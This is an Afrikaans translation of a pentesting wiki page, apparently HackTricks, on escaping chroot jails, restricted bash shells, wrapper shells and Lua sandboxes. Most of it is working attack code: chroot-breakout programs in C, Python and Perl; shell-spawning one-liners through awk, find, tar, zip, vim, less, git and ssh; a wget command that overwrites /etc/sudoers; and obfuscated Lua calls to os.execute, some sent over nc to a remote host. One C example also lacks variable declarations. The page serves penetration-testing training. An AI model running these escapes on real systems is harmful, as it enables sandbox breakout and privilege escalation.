# <span class="translation-source-anchor" id="escaping-from-jails"></span>Ontsnapping uit tronkcelle

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Soek in** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **of jy enige binêre lêer met die eienskap "Shell" kan uitvoer**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Ontsnapping uit chroot-omgewings

Uit [Wikipedia](https://en.wikipedia.org/wiki/Chroot#Limitations): Die chroot-meganisme is **nie bedoel om te beskerm** teen opsetlike peutery deur **bevoorregte** (**root**-)**gebruikers**. Op die meeste stelsels stapel chroot-kontekste nie behoorlik nie, en programme binne chroot-omgewings **met voldoende regte kan ’n tweede chroot uitvoer om daaruit te ontsnap**.\
Gewoonlik beteken dit dat jy root binne die chroot moet wees om te ontsnap.<sup>[[4]](#references)</sup>

> [!TIP]
> Die **hulpmiddel** [**chw00t**](https://github.com/earthquake/chw00t) is geskep om die volgende scenario’s uit te buit en uit `chroot` te ontsnap.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + huidige werkgids

> [!WARNING]
> As jy **root** binne ’n chroot is, **kan jy ontsnap** deur **nog ’n chroot** te skep. Dit is omdat twee chroots nie gelyktydig kan bestaan nie (in Linux). As jy dus ’n gids skep en dan ’n **nuwe chroot** in daardie nuwe gids **skep terwyl jy buite dit is**, sal jy nou **buite die nuwe chroot** wees en dus in die lêerstelsel wees.
>
> Dit gebeur omdat chroot gewoonlik NIE jou werkgids na die aangeduide gids verskuif nie. Jy kan dus ’n chroot skep, maar steeds daarbuite wees.<sup>[[4]](#references)[[5]](#references)</sup>

Gewoonlik sal jy die `chroot`-binêre lêer nie binne ’n chroot-tronk vind nie, maar jy **kan ’n binêre lêer saamstel, oplaai en uitvoer** :

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + gestoorde lêerbeskrywer

> [!WARNING]
> Dit is soortgelyk aan die vorige geval, maar in hierdie geval **stoor die aanvaller ’n lêerbeskrywer na die huidige gids** en **skep dan die chroot in ’n nuwe gids**. Uiteindelik, aangesien hy **toegang** tot daardie **FD** **buite** die chroot het, kry hy toegang daartoe en **ontsnap** hy.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + fork + UDS (Unix-domeinsokke)

> [!WARNING]
> FD kan via Unix-domeinsokke gestuur word, dus:
>
> - Skep ’n kinderproses (fork)
> - Skep UDS sodat die ouer- en kinderproses kan kommunikeer
> - Voer chroot in ’n kinderproses in ’n ander vouer uit
> - Skep in die ouerproses ’n FD van ’n vouer wat buite die nuwe kinderproses se chroot is
> - Stuur daardie FD met die UDS na die kinderproses
> - Die kinderproses doen chdir na daardie FD en, omdat dit buite sy chroot is, ontsnap dit uit die tronk.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Wortel + Monteer

> [!WARNING]
>
> - Monteer die root-toestel (/) in ’n vouer binne die chroot
> - Voer chroot na daardie vouer uit
>
> Dit is moontlik in Linux.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--proc"></span>Wortel + /proc

> [!WARNING]
>
> - Monteer procfs in ’n vouer binne die chroot (indien dit nog nie daar is nie)
> - Soek ’n pid met ’n ander root/cwd-inskrywing, soos: /proc/1/root
> - Voer chroot na daardie inskrywing uit.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="root--fork"></span>Wortel(?) + Vurk

> [!WARNING]
>
> - Skep ’n Fork (kinderproses), voer chroot uit na ’n ander vouer dieper in die FS en doen CD daarin
> - Skuif vanuit die ouerproses die vouer waarin die kinderproses is na ’n vouer vóór die kinders se chroot
> - Hierdie kinderproses sal homself buite die chroot bevind.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - Of ’n proses met `ptrace` kan koppel, hang af van geloofsbriewe, vermoëns en geaktiveerde sekuriteitsmodules soos Yama; foutopsporing deur dieselfde gebruiker kan dus deur stelselbeleid beperk word.<sup>[[8]](#references)</sup>
> - As koppeling toegelaat word, kan jy met ptrace by ’n proses inskakel en ’n shellcode daarin uitvoer ([sien hierdie voorbeeld](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Bash-tronke

### <span class="translation-source-anchor" id="enumeration"></span>Opsomming

Kry inligting oor die tronk:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>Verander PATH

Kyk of jy die PATH-omgewingsveranderlike kan verander.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>Gebruik vim

As Vim beskikbaar is, stel sy `shell`-opsie in op ’n dop wat jy kan uitvoer en roep `:shell` aan.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Blaaiers en hulpskerms

Baie beperkte omgewings laat steeds **blaaiers** of **hulpskerms** beskikbaar. Dit is gewoonlik makliker om te misbruik as om `PATH` te probeer herbou.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

As `git` beskikbaar is, stuur die `--paginate`-opsie die uitvoer na `less` of `$PAGER`, wat nuttig is wanneer ’n ontsnappingsroete uit die blaaier beskikbaar is.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Algemene GTFOBins-eenreëlopdragte

Sodra jy weet watter binaries bereikbaar is, toets eers die voor die hand liggende dop-aanroepers:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

As jy slegs **argumente kan invoeg** by ’n toegelate opdrag (in plaas daarvan om dit vrylik uit te voer), kyk ook na **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>Skep skrip

Kyk of jy ’n uitvoerbare lêer kan skep met _/bin/bash_ as inhoud

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>Kry bash vanaf SSH

As jy via ssh toegang verkry, kan jy dikwels die bediener vra om ’n **ander program** uit te voer in plaas van die beperkte aanmeldingsdop.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

As `ssh` een van die min binaries is wat plaaslik toegelaat word, onthou dat dit ook as ’n **GTFOBin** misbruik kan word; sy `LocalCommand`- en `ProxyCommand`-opsies voer plaaslik gekonfigureerde helperopdragte uit.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Verklaar

In Bash herlei ’n nameref toewysings na ’n ander veranderlike, terwyl die byvoeging van ’n element by `BASH_CMDS` daardie opdrag by Bash se interne opdrag-hashtabel voeg.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Wget se `-O`-opsie skryf afgelaaide inhoud na die gespesifiseerde uitvoerlêer; as daardie pad skryfbaar is, kan dit ’n lêer soos `/etc/sudoers` oorskryf.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Beperkte dopomhulsels (`git-shell`, `rssh`, `lshell`)

Sommige omgewings plaas jou nie in ’n gewone `rbash` nie, maar in **omhulsels** soos `git-shell`, `rssh` of `lshell`:

- `git-shell` aanvaar slegs Git-opdragte aan die bedienerkant, plus enigiets wat in `~/git-shell-commands/` voorkom. As daardie gids bestaan, voer `help` uit om die toegelate pasgemaakte aksies te lys. As jy daarheen kan **skryf** , word enige uitvoerbare lêer wat in daardie gids geplaas word, bereikbaar.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` laat gewoonlik net `scp`, `sftp`, `rsync` of Git-agtige bewerkings toe. Fokus in dié gevalle eers op **lêerskryfmetodes** : laai `authorized_keys`, ’n dop-opstartlêer of ’n helperskrip op na ’n skryfbare plek en koppel dan weer met `ssh -t ...`.
- As die omhulsel slegs die opdragreël filtreer, lys die bereikbare binaries en skakel dan terug na **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="other-tricks"></span>Ander truuks

Kyk ook:

- [**Fireshell Security – Tegnieke om beperkings in Linux-doppe te omseil**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS – Om beperkte Linux-doppe te omseil**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Die bladsy kan ook interessant wees:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Python-gevangenisse

Wenke om uit Python-gevangenisse te ontsnap op die volgende bladsy:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Lua-gevangenisse

Op hierdie bladsy kan jy die globale funksies vind waartoe jy binne Lua toegang het: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Die standaardfunksies `load`, `string.char` en `os.execute` kan hierdie kodeblok bou en uitvoer wanneer hulle beskikbaar is.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

’n Tabel-funksie kan ook met `rawget` verkry word in plaas van met puntsintaksis.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Gebruik `pairs` om die elemente van ’n biblioteektabel op te som.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

Die volgorde waarin `pairs` tabelindekse opsom, is nie gespesifiseer nie; moet dus nie daarop staatmaak dat ’n bepaalde funksie eerste verskyn nie. As jy een spesifieke funksie moet uitvoer, kan jy ’n brute-force-aanval uitvoer deur verskillende Lua-omgewings te laai en die eerste funksie van die biblioteek aan te roep.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Kry ’n interaktiewe Lua-dop**: As jy in ’n beperkte Lua-dop is, kan jy ’n nuwe Lua-dop kry (hopelik sonder beperkings) deur `debug.debug()` aan te roep, wat ’n interaktiewe modus betree.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Chw00t: Hoe om uit verskeie chroot-oplossings te ontsnap (Bucsay Balazs, DeepSec-aanbieding en skyfies)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [GNU Bash-verwysingshandleiding – Die beperkte dop](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – Linux-handleidingbladsy](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – hulpmiddel om chroot te ontsnap](https://github.com/earthquake/chw00t)
- [6] [unix(7) – Linux-handleidingbladsy](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – Linux-handleidingbladsy](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – Linux-handleidingbladsy](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – Vim-dokumentasie](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Bash-ingeboude funksies – GNU Bash-verwysingshandleiding](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Bash-veranderlikes – GNU Bash-verwysingshandleiding](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [GNU Wget-handleiding](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – OpenBSD-handleidingbladsy](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – OpenBSD-handleidingbladsy](https://man.openbsd.org/ssh_config)
- [16] [Lua 5.4-verwysingshandleiding](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: Lys van ontginningsvektore vir argumentinspuiting](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
